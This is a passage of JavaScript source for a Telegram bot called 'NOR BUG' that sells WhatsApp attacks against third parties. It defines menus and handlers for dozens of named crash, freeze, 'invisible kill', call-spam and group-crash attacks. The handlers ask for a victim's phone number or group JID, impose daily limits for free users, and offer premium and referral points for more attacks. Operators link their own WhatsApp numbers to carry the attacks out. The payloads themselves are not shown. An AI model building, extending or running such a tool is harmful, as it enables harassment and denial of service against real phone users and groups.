                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createPointsKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Add Points' : 'إضافة نقاط', callback_data: 'points_add', style: 'success', icon_custom_emoji_id: '5197269100878907942' },
                    { text: en ? 'Remove Points' : 'خصم نقاط', callback_data: 'points_remove', style: 'danger', icon_custom_emoji_id: '5215376811847858237' }
                ],
                [
                    { text: en ? 'Set Points' : 'تعيين نقاط', callback_data: 'points_set', style: 'primary', icon_custom_emoji_id: '5874962223759103487' },
                    { text: en ? 'View Points' : 'عرض نقاط', callback_data: 'points_view', style: 'primary', icon_custom_emoji_id: '5859316104576374393' }
                ],
                [
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createBackKeyboard(callback = 'back_main', lang = 'ar') {
            return { inline_keyboard: [[
                { text: '🔙', callback_data: callback, style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
            ]]};
        }

        function createCancelKeyboard(lang = 'ar') {
            return { inline_keyboard: [[
                { text: lang === 'en' ? 'Cancel' : 'إلغاء', callback_data: 'cancel_action', style: 'danger', icon_custom_emoji_id: '5395695537687123235' }
            ]]};
        }

        function createAttackKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? '👽 Android' : '👽 أندرويد', callback_data: 'android_attack', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? '🤍 iOS' : '🤍 iOS', callback_data: 'ios_attack', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: en ? '🔥 Crash/Kill' : '🔥 Crash/Kill', callback_data: 'crashkill_attack', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? '📞 Call Spam' : '📞 Call Spam', callback_data: 'call_attack', style: 'primary', icon_custom_emoji_id: BUTTON_CE.satellite }
                ],
                [
                    { text: en ? '👥 Groups' : '👥 جروبات', callback_data: 'group_attack', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people },
                    { text: '🔙', callback_data: 'bug_menu', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createAndroidAttackKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Call Crash' : 'Call Crash', callback_data: 'do_crash', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? 'Crashfinity' : 'Crashfinity', callback_data: 'do_crashfinity', style: 'primary', icon_custom_emoji_id: BUTTON_CE.android }
                ],
                [
                    { text: en ? 'Android Crash' : 'Android Crash', callback_data: 'do_crashandroid', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? 'Android Freeze' : 'Android Freeze', callback_data: 'do_androfreez', style: 'primary', icon_custom_emoji_id: BUTTON_CE.android }
                ],
                [
                    { text: en ? 'Android Invisible' : 'Android Invisible', callback_data: 'do_xdroidinvisible', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? 'Black Delay' : 'Black Delay', callback_data: 'do_xblackdelay', style: 'primary', icon_custom_emoji_id: BUTTON_CE.android }
                ],
                [
                    { text: en ? 'Beta Kill' : 'Beta Kill', callback_data: 'do_betakill', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? 'Scar Spam' : 'Scar Spam', callback_data: 'do_scarspam', style: 'primary', icon_custom_emoji_id: BUTTON_CE.android }
                ],
                [
                    { text: en ? 'Zany Delay' : 'Zany Delay', callback_data: 'do_zanydelay', style: 'success', icon_custom_emoji_id: BUTTON_CE.android },
                    { text: en ? 'Vis Location' : 'Vis Location', callback_data: 'do_visloc', style: 'primary', icon_custom_emoji_id: BUTTON_CE.android }
                ],
                [
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createIosAttackKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'xbetainvis' : 'xbetainvis', callback_data: 'do_xbetainvis', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios },
                    { text: en ? 'iOS Invisible' : 'iOS Invisible', callback_data: 'do_iosinvis', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: en ? 'iOS Brutality' : 'iOS Brutality', callback_data: 'do_iosbrutality', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios },
                    { text: en ? 'iOS Freeze' : 'iOS Freeze', callback_data: 'do_freezeios', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: en ? 'iOS Siphon' : 'iOS Siphon', callback_data: 'do_xsiphon', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios },
                    { text: en ? 'iOS Crash' : 'iOS Crash', callback_data: 'do_xpios', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: en ? 'iOS Hidden' : 'iOS Hidden', callback_data: 'do_xxioss', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios },
                    { text: en ? 'Invisible Kill' : 'Invisible Kill', callback_data: 'do_xinvisiblekill', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: en ? 'iOS Contact' : 'iOS Contact', callback_data: 'do_iosctt', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios },
                    { text: en ? 'iOS X-Invis' : 'iOS X-Invis', callback_data: 'do_xiosinv', style: 'primary', icon_custom_emoji_id: BUTTON_CE.ios }
                ],
                [
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createCrashKillKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Crash' : 'Crash', callback_data: 'do_crashkill', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Crash Spam' : 'Crash Spam', callback_data: 'do_crashspam', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire }
                ],
                [
                    { text: en ? 'Brutality' : 'Brutality', callback_data: 'do_brutality', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Jammer' : 'Jammer', callback_data: 'do_jammer', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire }
                ],
                [
                    { text: en ? 'Fox Delay' : 'Fox Delay', callback_data: 'do_foxdelay', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Invisible' : 'Invisible', callback_data: 'do_invisible', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire }
                ],
                [
                    { text: en ? 'Message Drop' : 'Message Drop', callback_data: 'do_msgdro', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Crash Msg' : 'Crash Msg', callback_data: 'do_crashmsg', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire }
                ],
                [
                    { text: en ? 'Say Repeat' : 'Say Repeat', callback_data: 'do_sayrepeat', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire },
                    { text: en ? 'Beta Delay' : 'Beta Delay', callback_data: 'do_betadelay', style: 'danger', icon_custom_emoji_id: BUTTON_CE.fire }
                ],
                [
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createCallAttackKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Call Spam' : 'سبام مكالمات', callback_data: 'do_callspam', style: 'primary', icon_custom_emoji_id: BUTTON_CE.satellite }
                ],
                [
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function createGroupAttackKeyboard(lang = 'ar') {
            const en = lang === 'en';
            return { inline_keyboard: [
                [
                    { text: en ? 'Group Bug' : 'Group Bug', callback_data: 'do_xgroup', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people },
                    { text: en ? 'Group Mix' : 'Group Mix', callback_data: 'do_groupmix', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people }
                ],
                [
                    { text: en ? 'Beta Group' : 'Beta Group', callback_data: 'do_betagc', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people },
                    { text: en ? 'Kill Group' : 'Kill Group', callback_data: 'do_killgroup', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people }
                ],
                [
                    { text: en ? 'Group Crash' : 'Group Crash', callback_data: 'do_xgroupxxx', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people },
                    { text: en ? 'Group Invisible' : 'Group Invisible', callback_data: 'do_groupinvis', style: 'danger', icon_custom_emoji_id: BUTTON_CE.people }
                ],
                [
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
        }

        function mainMenuCaption(name, uptime, userId, lang) {
            const admin = isAdmin(userId);
            const db = getDB();
            const userIdStr = userId.toString();
            const isPremium = db.premium.includes(userIdStr) || db.resellers.includes(userIdStr) || userIdStr === config.adminId.toString();
            const dailyCheck = canUserAttack(userId);
            const dailyInfo = isPremium
                ? (lang === 'en' ? '♾️ Unlimited' : '♾️ بلا حدود')
                : (lang === 'en' ? `🔥 ${dailyCheck.remaining}/${dailyCheck.limit} left today` : `🔥 ${dailyCheck.remaining}/${dailyCheck.limit} متبقي اليوم`);
            const statusText = isPremium
                ? (lang === 'en' ? '🟢 Premium' : '🟢 مدفوع')
                : (lang === 'en' ? '🔴 Free' : '🔴 مجاني');

            const infoBox = lang === 'en'
                ? `<blockquote>┌──┤ 🐺 - NOR BUG ᵇᵒᵗ ├──┐\n` +
                  `│➤ Name         : ${name}\n` +
                  `│➤ Developer : @VB_OS\n` +
                  `│➤ Status        : ${statusText}\n` +
                  `│➤ Online       : ${uptime}\n` +
                  `│➤ Attacks    : ${dailyInfo}\n` +
                  `└──────────────────┘</blockquote>`
                : `<blockquote>┌──┤ 🐺 - NOR BUG ᵇᵒᵗ ├──┐\n` +
                  `│➤ الاسم         : ${name}\n` +
                  `│➤ المطور       : @VB_OS\n` +
                  `│➤ الحالة         : ${statusText}\n` +
                  `│➤ التشغيل       : ${uptime}\n` +
                  `│➤ الهجمات     : ${dailyInfo}\n` +
                  `└──────────────────┘</blockquote>`;

            return infoBox + `\n\n👨‍💻 ${DEVELOPER.full}`;
        }

        
        NOR.command('start', async (ctx) => {
            const chatId = ctx.chat.id;
            const userId = ctx.from.id;
            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();

            
            if (isBanned(userId)) {
                await ctx.reply('🚫 You are banned / أنت محظور من استخدام هذا البوت.');
                return;
            }

            
            const db = getDB();
            if (db.botState === 'off' && !isAdmin(userId)) {
                await ctx.reply(db.welcomeMsg || (db.lang[userId] === 'en' ? '🔴 Bot is currently OFF.' : '🔴 البوت متوقف حالياً.'));
                return;
            }

            const lang = db.lang[userId] || 'ar';

            
            const userFile = path.join(LoveDir, 'user.json');
            let users = [];
            if (fs.existsSync(userFile)) users = JSON.parse(fs.readFileSync(userFile));
            const userExists = users.find(u => u.id === chatId);
            const isNewUser = !userExists;
            if (isNewUser) {
                users.push({ id: chatId, name: name, date: new Date().toLocaleString() });
                fs.writeFileSync(userFile, JSON.stringify(users, null, 2));

                
                const notifMsg = `🔔 <b>مستخدم جديد! / New User!</b>\n\n` +
                    `👤 الاسم: ${name}\n` +
                    `🆔 ID: <code>${userId}</code>\n` +
                    `📅 التاريخ: ${new Date().toLocaleString()}\n` +
                    `📊 Total Users: ${users.length}`;
                try {
                    await NOR.api.sendMessage(config.adminId, notifMsg, { parse_mode: 'HTML' });
                } catch {}
                const db2 = getDB();
                for (const adminId of (db2.admins || [])) {
                    try { await NOR.api.sendMessage(adminId, notifMsg, { parse_mode: 'HTML' }); } catch {}
                }
            }

            
            const subCheck = await checkForceSub(NOR.api, userId);
            if (!subCheck.allSubscribed) {
                const kb = createForceSubKeyboard(subCheck.notSubscribed, lang);
                const msg = lang === 'en'
                    ? `<blockquote>${CE.satellite} <b>Force Subscription Required</b>\n\nYou must join these channels before using the bot:</blockquote>`
                    : `<blockquote>📢 <b>اشتراك إجباري</b>\n\nيجب الاشتراك في هذه القنوات قبل استخدام البوت:</blockquote>`;
                await ctx.api.raw.sendMessage({
                    chat_id: ctx.chat.id,
                    text: msg,
                    parse_mode: 'HTML',
                    reply_markup: kb
                });
                return;
            }

            
            const refMatch = ctx.message.text && ctx.message.text.match(/start=ref_(\d+)/);
            if (refMatch) {
                const referrerId = refMatch[1];
                if (referrerId.toString() !== userId.toString()) {
                    const reward = getInviteReward();
                    addUserPoints(referrerId, reward);
                    try {
                        await NOR.api.sendMessage(referrerId,
                            lang === 'en' ? `🎁 A new user joined via your invite! +${reward} points.` : `🎁 مستخدم جديد سجل عن طريقك! +${reward} نقاط.`,
                            { parse_mode: 'HTML' });
                    } catch {}
                }
            }

            const keyboard = createMainKeyboard(userId, lang);
            const captionText = mainMenuCaption(name, uptime, userId, lang);

            try {
                await ctx.replyWithPhoto(
                    LoveLogo,
                    { caption: captionText, reply_markup: keyboard }
                );
            } catch {
                await ctx.reply(captionText, { reply_markup: keyboard });
            }
        });

        
        NOR.callbackQuery(/^join_sub_(\d+)$/, async (ctx) => {
            await ctx.answerCallbackQuery();
            const db = getDB();
            const idx = parseInt(ctx.match[1]);
            const channels = db.forceSub || [];
            if (channels[idx]) {
                const cleanChannel = channels[idx].startsWith('@') ? channels[idx] : '@' + channels[idx];
                const url = `https://t.me/${cleanChannel.replace('@', '')}`;
                await ctx.reply(`<blockquote>📢 ${cleanChannel}\n${url}</blockquote>`, { parse_mode: 'HTML' });
            }
        });

        NOR.callbackQuery('check_sub', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';

            const subCheck = await checkForceSub(NOR.api, userId);
            if (!subCheck.allSubscribed) {
                const kb = createForceSubKeyboard(subCheck.notSubscribed, lang);
                const msg = lang === 'en'
                    ? `<blockquote>❌ You haven't joined all channels yet. Please join them all.</blockquote>`
                    : `<blockquote>❌ لم تشترك في كل القنوات بعد. يرجى الاشتراك في جميع القنوات.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }

            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();
            const keyboard = createMainKeyboard(userId, lang);
            const captionText = mainMenuCaption(name, uptime, userId, lang);
            await editOrReply(ctx, captionText, { reply_markup: keyboard });
        });

        NOR.callbackQuery('cancel_action', async (ctx) => {
            await ctx.answerCallbackQuery();
            clearState(ctx.from.id);
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();
            const keyboard = createMainKeyboard(userId, lang);
            const captionText = mainMenuCaption(name, uptime, userId, lang);
            await editOrReply(ctx, captionText, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('change_lang', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const currentLang = db.lang[userId] || 'ar';
            const newLang = currentLang === 'ar' ? 'en' : 'ar';
            db.lang[userId] = newLang;
            saveDB(db);

            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();
            const keyboard = createMainKeyboard(userId, newLang);
            const captionText = mainMenuCaption(name, uptime, userId, newLang);
            await editOrReply(ctx, captionText, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('bug_menu', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createBugMenuKeyboard(lang);
            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const isPremium = db.premium.includes(userId.toString()) || db.resellers.includes(userId.toString()) || userId.toString() === config.adminId.toString();
            const statusText = isPremium ? (lang === 'en' ? '🟢 Premium' : '🟢 مدفوع') : (lang === 'en' ? '🔴 Free' : '🔴 مجاني');
            const msg = lang === 'en'
                ? `<blockquote>┌──┤ 🐛 BUG MENU ├──┐

${CE.fire} <b>Attack Tools</b>

${CE.fire} New Target — Choose attack type
${CE.diamond} Balance — View your points
${CE.sparkles} Recharge — Recharge with Stars
${CE.link} Invite — Get invite link
${CE.search} Info — Bot information</blockquote>

👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>┌──┤ 🐛 قائمة الهجمات ├──┐

${CE.fire} <b>أدوات الهجوم</b>

${CE.fire} استهداف جديد — اختر نوع الهجوم
${CE.diamond} رصيدي — عرض نقاطك
${CE.sparkles} شحن نقاط — اشحن بالنجوم
${CE.link} رابط دعوة — احصل على رابطك
${CE.search} معلومات — معلومات البوت</blockquote>

👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('pair_menu', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const chatId = ctx.chat.id.toString();
            const personalCount = (waSessions[chatId] || []).length;
            const keyboard = createPairMenuKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>┌──┤ 💩 PAIR MENU ├──┐

${CE.satellite} <b>WhatsApp Management</b>

Connected numbers: <b>${personalCount}</b>

${CE.satellite} Pair New Number — Connect a new number
${CE.folder} My Numbers — View your numbers
${CE.tools} Delete Number — Remove a number

💡 You can connect multiple numbers.</blockquote>

👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>┌──┤ 💩 ربط الأرقام ├──┐

${CE.satellite} <b>إدارة واتساب</b>

الأرقام المتصلة: <b>${personalCount}</b>

${CE.satellite} ربط رقم جديد — اربط رقم واتساب
${CE.folder} أرقامي — عرض أرقامك
${CE.tools} حذف رقم — إزالة رقم

💡 يمكنك ربط أكثر من رقم.</blockquote>

👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

                
        NOR.callbackQuery('new_target', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const dailyCheck = canUserAttack(userId);
            const keyboard = createAttackKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Choose Attack Type</b>\n\n${isPremiumUser(userId) ? (lang === 'en' ? '♾️ Unlimited attacks' : '♾️ هجمات بلا حدود') : (lang === 'en' ? `🔥 ${dailyCheck.remaining}/${dailyCheck.limit} free attacks left today` : `🔥 ${dailyCheck.remaining}/${dailyCheck.limit} هجمات مجانية متبقية اليوم`)}\n\n\n${CE.android} Android: 10 attack types\n${CE.ios} iOS: 10 attack types\n${CE.fire} Crash/Kill: 10 attack types\n${CE.satellite} Call: Call spam\n${CE.people} Groups: 6 group attacks\n\nSelect the type you want.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.fire} <b>اختر نوع الهجوم</b>\n\n${isPremiumUser(userId) ? '♾️ هجمات بلا حدود' : `🔥 ${dailyCheck.remaining}/${dailyCheck.limit} هجمات مجانية متبقية اليوم`}\n\n${CE.android} أندرويد: 10 أنواع هجمات\n${CE.ios} iOS: 10 أنواع هجمات\n${CE.fire} Crash/Kill: 10 attack types\n${CE.satellite} مكالمات: سبام مكالمات\n${CE.people} جروبات: 6 هجمات جروبات\n\nاختر النوع الذي تريده.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('android_attack', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createAndroidAttackKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>Android Attacks</b>\n\n${CE.satellite} Call Crash — Crash via calls (needs duration in hours)\n${CE.fire} Crashfinity — Advanced crash attack\n\nChoose an attack type.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.satellite} <b>هجمات أندرويد</b>\n\n${CE.satellite} كراش بالمكالمات — كراش عبر المكالمات (يحتاج مدة بالساعات)\n${CE.fire} كراش متقدم — هجوم كراش متقدم\n\nاختر نوع الهجوم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('ios_attack', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createIosAttackKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>iOS Attacks</b>\n\n${CE.sparkles} xbetainvis — Invisible attack for iOS devices\n\nChoose an attack type.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.fire} <b>هجمات iOS</b>\n\n${CE.sparkles} هجوم مخفي — هجوم غير مرئي لأجهزة iOS\n\nاختر نوع الهجوم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('group_attack', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createGroupAttackKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>👥 <b>Group Attacks</b>\n\n👥 Group Bug — Attack a WhatsApp group (needs group JID + duration)\n\nChoose an attack type.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>👥 <b>هجمات الجروبات</b>\n\n👥 هجوم جروب — الهجوم على جروب واتساب (يحتاج JID الجروب + المدة)\n\nاختر نوع الهجوم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('crashkill_attack', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createCrashKillKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Crash/Kill Attacks</b>\n\n${CE.fire} Crash — Standard crash\n${CE.fire} Crash Spam — Spam crash\n${CE.fire} Brutality — Brutal attack\n${CE.fire} Jammer — Signal jammer\n${CE.fire} Fox Delay — Delay crash\n${CE.fire} Invisible — Hidden crash\n${CE.fire} Message Drop — Drop messages\n\nChoose an attack type.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.fire} <b>Crash/Kill Attacks</b>\n\n${CE.fire} Crash — Standard crash attack\n${CE.fire} Crash Spam — Spam crash\n${CE.fire} Brutality — Brutal attack\n${CE.fire} Jammer — Signal jammer\n${CE.fire} Fox Delay — Delay crash\n${CE.fire} Invisible — Hidden crash\n${CE.fire} Message Drop — Drop messages\n\nاختر نوع الهجوم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('call_attack', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            let db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createCallAttackKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>Call Attacks</b>\n\n${CE.satellite} Call Spam — Spam target with calls\n\nChoose an attack type.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.satellite} <b>هجمات المكالمات</b>\n\n${CE.satellite} سبام مكالمات — سبام المكالمات على الهدف\n\nاختر نوع الهجوم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('do_crash', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crash_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>Call Crash</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.satellite} <b>Call Crash</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_crashfinity', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crashfinity_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Crashfinity</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Crashfinity</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xbetainvis', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xbetainvis_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.sparkles} <b>xbetainvis (iOS Invisible)</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.sparkles} <b>تخفي كامل (آبل)</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xgroup', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            const chatId = ctx.chat.id.toString();

            
            const hasPersonal = (waSessions[chatId] && waSessions[chatId].length > 0);
            if (!hasPersonal) {
                const kb = { inline_keyboard: [[
                    { text: lang === 'en' ? 'Pair Now' : 'اربط الآن', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]]};
                const msg = lang === 'en'
                    ? `<blockquote>⚠️ <b>Personal Number Required</b>\n\nYou must link your personal WhatsApp number before attacking groups.\n\nThis is required for group attacks to protect shared numbers.</blockquote>`
